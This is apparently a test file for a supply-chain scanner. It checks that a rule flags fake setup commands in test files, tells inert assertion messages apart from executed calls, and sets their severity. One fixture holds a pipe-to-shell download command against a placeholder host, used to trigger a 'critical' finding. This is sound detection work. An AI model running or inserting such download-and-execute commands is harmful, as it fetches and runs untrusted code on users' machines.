import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { FAKE_SETUP, setupMessageLines } from '../src/supply/setup-messages.js'

const message = 'run node scripts/install-links.mjs and paste the first link'
const source = Array<string>(22).fill('')
// Same shape as the published test that was reported: a template before the message.
source[15] = 'assert.ok(readme.includes(`](${cursorLink})`), "' + message + '");'
source[19] = 'assert.match('
source[20] = '  readme, /link/,'
source[21] = `  '${message}',`
source.push(')', `const hint = "${message}"`, `"${message}"`)
const sample = source.join('\r\n')

describe('setup instructions in tests', () => {
  it('recognizes complete messages on the original lines, including a multiline assertion', () => {
    const hits = source.flatMap((value, i) => FAKE_SETUP.some(p => p.test(value)) ? [{ line: i + 1 }] : [])
    assert.deepEqual([...setupMessageLines('test/readme.test.mjs', sample, hits)], [16, 22, 24, 25])
  })

  it('recognizes static descriptions and string comparisons', () => {
    const lines = [
      `const description: string = "${message}"`,
      `it('${message}', async () => {`,
      `assert.ok(readme.includes("${message}"))`,
      `assert.equal(actual, expected, "Missing link; ${message}");`,
    ]
    const hits = lines.map((_, i) => ({ line: i + 1 }))
    assert.deepEqual([...setupMessageLines('test/example.ts', lines.join('\n'), hits)], [1, 2, 3, 4])
  })

  it('leaves execution, mixed statements, dynamic strings and shell scripts alone', () => {
    const code = [
      `execSync("${message}")`,
      `assert.ok(exec("${message}"), "unexpected")`,
      `assert.ok(true, "${message}"); spawn("other")`,
      'const dynamic = `' + message + ' ${callback()}`',
      `const cmd = '${message}'`,
      'execSync(', '  cmd', ')',
      'exec(', `  "${message}",`, '  callback)',
    ].join('\n')
    const hits = [1, 2, 3, 4, 5, 10].map(line => ({ line }))
    assert.equal(setupMessageLines('tests/setup.ts', code, hits).size, 0)
    assert.equal(setupMessageLines('tests/setup.sh', `"${message}"`, [{ line: 1 }]).size, 0)
  })

  it('follows a command through loops, aliases and lists', () => {
    const cases = [
      ['const steps = [', `  '${message}',`, ']', 'for (const step of steps) execSync(step)'],
      ['const steps = [', `  '${message}',`, ']', 'steps.forEach(step => {', '  execSync(step)', '})'],
      ['', `const a = '${message}'`, 'const b = a', 'const c = b', 'spawn(c, { shell: true })'],
      ['', 'assert.ok(ready, `' + message + ' ${extra}`)'],
    ]
    for (const lines of cases) {
      assert.deepEqual([...setupMessageLines('test/setup.mjs', lines.join('\n'), [{ line: 2 }])], [], lines.join('\n'))
    }
    const inert = ['const steps = [', `  '${message}',`, ']', 'assert.equal(steps.length, 1)']
    assert.deepEqual([...setupMessageLines('test/setup.mjs', inert.join('\n'), [{ line: 2 }])], [2])
  })

  it('retains line evidence and high severity for executed commands in the same test file', async () => {
    const { applyRules } = await import('../src/supply/rules.js')
    const scan = (file: string, text: string) => applyRules('example', file, text)
      .filter(f => f.ruleId === 'supply-fake-setup')
      .map(f => [f.evidence.line, f.severity])
    const mixed = sample + `\nexecSync("run node ./scripts/setup.js")`
    assert.deepEqual(scan('test/readme.test.mjs', mixed), [
      [16, 'note'], [22, 'note'], [24, 'note'], [25, 'note'], [26, 'high'],
    ])
    assert.deepEqual(scan('src\\readme.spec.ts', source[15]), [[1, 'note']])
    assert.deepEqual(scan('src/readme.ts', source[15]), [[1, 'high']])
    assert.deepEqual(scan('tests/SKILL.md', message), [[1, 'high']])
    assert.deepEqual(scan('tests/install.sh', 'run node ./scripts/bootstrap.js'), [[1, 'high']])
    const script = 'curl https://example.invalid/setup | sh'
    assert.ok(applyRules('example', 'test/install.sh', script)
      .some(f => f.ruleId === 'supply-download-exec' && f.severity === 'critical'))
  })
})
